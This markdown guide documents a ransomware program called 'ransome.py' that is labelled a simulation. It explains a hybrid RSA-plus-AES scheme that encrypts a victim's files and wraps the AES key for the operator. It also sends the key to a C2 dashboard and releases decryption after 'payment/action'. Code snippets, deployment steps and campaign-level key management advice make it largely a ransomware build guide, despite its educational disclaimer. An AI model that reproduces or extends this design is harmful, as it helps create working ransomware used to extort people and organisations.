# RSA + AES Hybrid Encryption Implementation Guide

## Overview

Your ransomware simulation now uses a **hybrid encryption scheme** combining RSA asymmetric encryption with AES symmetric encryption, providing a more realistic and secure ransomware architecture.

## Architecture Diagram

```
┌──────────┐                                    ┌─────────────────┐
│ Operator │                                    │  Victim System  │
└────┬─────┘                                    └────────┬────────┘
     │                                                   │
     │ 1. Generate RSA Key Pair                         │
     │    (Public + Private)                            │
     │                                                   │
     ├─────────────────────────────────────────────────►│
     │ 2. Embed PUBLIC KEY in ransome.py                │
     │                                                   │
     │                                                   │ 3. Ransomware Executes
     │                                                   │    ├─ Generate Random AES Key
     │                                                   │    ├─ Encrypt Files with AES
     │                                                   │    ├─ Encrypt AES Key with RSA Public
     │                                                   │    └─ Save Encrypted AES Key
     │                                                   │
     │◄──────────────────────────────────────────────────┤
     │ 4. Receive Encrypted AES Key                     │
     │    (via C2 server or local file)                 │
     │                                                   │
     │                                                   │ 5. User Completes Action
     │                                                   │    (Payment/Task)
     │                                                   │
     ├─────────────────────────────────────────────────►│
     │ 6. Send RSA PRIVATE KEY to victim                │
     │                                                   │
     │                                                   │ 7. Decryption Process
     │                                                   │    ├─ User enters RSA Private Key
     │                                                   │    ├─ Decrypt AES Key with RSA Private
     │                                                   │    └─ Decrypt Files with AES Key
     │                                                   │
```

## Encryption Flow

### Phase 1: Operator Setup (Before Deployment)

1. **Generate RSA Key Pair**
   ```bash
   python generate_rsa_keys.py
   ```
   
   This creates:
   - `rsa_public_key.pem` - Embed in ransomware
   - `rsa_private_key.pem` - Keep SECRET (operator only)

2. **Embed Public Key**
   - Copy content from `rsa_public_key.pem`
   - Replace `RSA_PUBLIC_KEY_PEM` variable in `ransome.py`

### Phase 2: Encryption (On Victim System)

1. **Random AES Key Generation**
   ```python
   aes_key = get_random_bytes(32)  # 256-bit AES key
   ```

2. **File Encryption with AES**
   ```python
   # For each file:
   cipher = AES.new(aes_key, AES.MODE_CBC, iv)
   encrypted_data = cipher.encrypt(pad(file_data, AES.block_size))
   ```

3. **AES Key Encryption with RSA**
   ```python
   cipher_rsa = PKCS1_OAEP.new(rsa_public_key)
   encrypted_aes_key = cipher_rsa.encrypt(aes_key)
   ```

4. **Storage**
   - Encrypted files: `filename.ext.encrypted`
   - Encrypted AES key: `encrypted_aes_key.bin`
   - Metadata: `encryption_key.txt`

### Phase 3: Decryption (After User Action)

1. **User Receives RSA Private Key**
   - Operator sends the private key after payment/action
   - User pastes entire PEM content into decryption UI

2. **AES Key Recovery**
   ```python
   cipher_rsa = PKCS1_OAEP.new(rsa_private_key)
   aes_key = cipher_rsa.decrypt(encrypted_aes_key)
   ```

3. **File Decryption**
   ```python
   cipher = AES.new(aes_key, AES.MODE_CBC, iv)
   decrypted_data = unpad(cipher.decrypt(encrypted_data), AES.block_size)
   ```

## Key Files

### On Victim System
- `encrypted_aes_key.bin` - RSA-encrypted AES key (binary)
- `encryption_key.txt` - Metadata and base64 encoded encrypted key
- `Machine_id.txt` - Unique machine identifier
- `*.encrypted` - AES-encrypted files

### Operator Side
- `rsa_private_key.pem` - **SECRET** - Used for decryption
- `rsa_public_key.pem` - Public - Embedded in ransomware

## Security Benefits

### 1. **Key Separation**
- AES key never leaves the system unencrypted
- Only encrypted AES key is transmitted/stored
- Operator controls decryption via RSA private key

### 2. **Performance**
- Fast AES encryption for large files
- RSA only encrypts the small AES key (32 bytes)

### 3. **Scalability**
- Same RSA key pair can be used for multiple victims
- Each victim gets unique AES key
- Operator can decrypt any victim's files with single private key

### 4. **Realistic Ransomware Behavior**
- Mimics real-world ransomware architecture
- Demonstrates hybrid encryption schemes
- Educational value for cybersecurity training

## Usage Instructions

### For Operator (You)

1. **Generate Keys**
   ```bash
   python generate_rsa_keys.py
   ```

2. **Update Ransomware**
   - Copy public key to `ransome.py`
   - Keep private key secure

3. **Deploy Ransomware**
   ```bash
   python ransome.py
   ```

4. **After Victim Action**
   - Provide `rsa_private_key.pem` content to victim
   - Victim pastes into decryption UI

### For Victim (Testing)

1. **When Files Are Encrypted**
   - Note the machine ID
   - Contact "operator" (yourself for testing)

2. **Receive Private Key**
   - Get RSA private key from operator
   - Open `rsa_private_key.pem` and copy ALL content

3. **Decrypt Files**
   - Paste entire private key (including BEGIN/END markers)
   - Click "START DECRYPTION"
   - Wait for process to complete

## Testing the Implementation

### Step 1: Generate Keys
```bash
python generate_rsa_keys.py
```

### Step 2: Update Public Key
Open `ransome.py` and replace `RSA_PUBLIC_KEY_PEM` with generated public key.

### Step 3: Run Encryption
```bash
python ransome.py
```

### Step 4: Test Decryption
1. Open the decryption UI
2. Copy entire content from `rsa_private_key.pem`
3. Paste into the key entry field
4. Click "START DECRYPTION"

## Important Notes

⚠️ **SECURITY WARNINGS**

1. **Private Key Security**
   - NEVER embed private key in ransomware
   - NEVER share private key publicly
   - Keep secure backups

2. **Testing Only**
   - This is for educational purposes
   - Only use in controlled test environments
   - Current config targets: `C:\Users\Vashu\testing`

3. **Key Management**
   - One RSA key pair per campaign
   - Track which victims have which encrypted keys
   - Maintain secure key storage

## Code Changes Summary

### New Imports
```python
from Crypto.Cipher import PKCS1_OAEP
from Crypto.PublicKey import RSA
```

### New Variables
```python
RSA_PUBLIC_KEY_PEM = """..."""  # Embedded public key
```

### New Methods
- `encrypt_aes_key_with_rsa()` - Encrypts AES key with RSA
- Modified `save_key_locally()` - Saves encrypted AES key
- Modified `send_key_to_dashboard()` - Sends encrypted key to C2
- Modified `start_decryption()` - Decrypts using RSA private key

## Troubleshooting

### "Invalid RSA private key format"
- Ensure you copied the ENTIRE key including:
  ```
  -----BEGIN RSA PRIVATE KEY-----
  ...
  -----END RSA PRIVATE KEY-----
  ```

### "Encrypted AES key file not found"
- Check if `encrypted_aes_key.bin` exists in testing directory
- Ensure encryption completed successfully

### "Decryption failed"
- Verify you're using the correct private key
- Check if public key in ransomware matches your key pair
- Ensure files were encrypted with current public key

## Future Enhancements

- [ ] Support for multiple RSA key pairs
- [ ] Key escrow system
- [ ] Automated key distribution via C2
- [ ] Key rotation mechanisms
- [ ] Enhanced logging and audit trails

---

**Educational Use Only** - This implementation is for cybersecurity education and authorized testing only.
